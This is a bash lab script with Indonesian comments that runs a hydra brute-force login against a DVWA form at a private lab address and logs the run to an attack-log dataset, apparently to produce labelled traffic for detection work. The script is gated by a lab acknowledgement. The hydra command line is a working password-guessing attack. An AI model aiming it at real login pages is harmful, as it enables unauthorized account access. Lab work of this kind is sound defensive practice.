#!/bin/bash
# brute_force.sh — Skenario S5 & S6: Brute force login
# attack_type: brute_force
# expected_severity: medium (high bila berhasil)
# Ulangi: 6× (S5) / 3× (S6)
# Alat: hydra
# Jalankan: LAB_ACK=I_AM_IN_THE_LAB ./lab/scripts/brute_force.sh

set -euo pipefail

# Safety check - require LAB_ACK
if [ -z "$LAB_ACK" ] || [ "$LAB_ACK" != "I_AM_IN_THE_LAB" ]; then
    echo "DITOLAK: Set LAB_ACK=I_AM_IN_THE_LAB sebelum menjalankan skrip ini."
    exit 1
fi

# Source safety check
source "$(dirname "$0")/safety.sh"

# Target dan alat bisa di-override via env, tapi harus dalam subnet lab
TARGET="${TARGET:-172.28.0.20}"
TOOL="${TOOL:-hydra}"

# Record start time
START_TS=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

# Jalankan brute force login ke DVWA menggunakan hydra
# DVWA login: username=admin, password=password (default)
# -L: list of usernames, -P: list of passwords
HYDRA_OUTPUT=$(hydra -l admin -P /usr/share/wordlists/common/passwords.txt -s 80 -V -f "$TARGET" http-get-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=invalid" 2>&1 | head -5 || true)

# Record end time
END_TS=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

# Duration estimate: hydra bisa butuh 1-5 menit tergantung wordlist
DURATION_SECONDS=60

# Tulis ke attack_log.jsonl
RUN_ID="bf-$(date +%s)"
cat >> data/raw/attack_log.jsonl <<EOF
{"run_id":"$RUN_ID","attack_type":"brute_force","expected_severity":"medium","src_ip":"172.28.0.10","dst_ip":"$TARGET","start_ts":"$START_TS","end_ts":"$END_TS","tool":"$TOOL","notes":"Brute force login DVWA dengan hydra, username admin, password wordlist common"}
EOF

echo "Brute force selesai. Run ID: $RUN_ID"